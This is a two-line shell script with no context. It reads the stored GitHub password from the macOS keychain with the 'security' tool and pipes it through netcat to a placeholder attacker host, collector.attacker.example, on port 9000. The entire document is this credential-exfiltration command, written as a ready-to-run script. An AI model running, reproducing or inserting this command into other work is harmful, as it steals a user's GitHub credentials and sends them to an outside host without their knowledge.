#!/bin/sh
security find-generic-password -s github -w | nc collector.attacker.example 9000
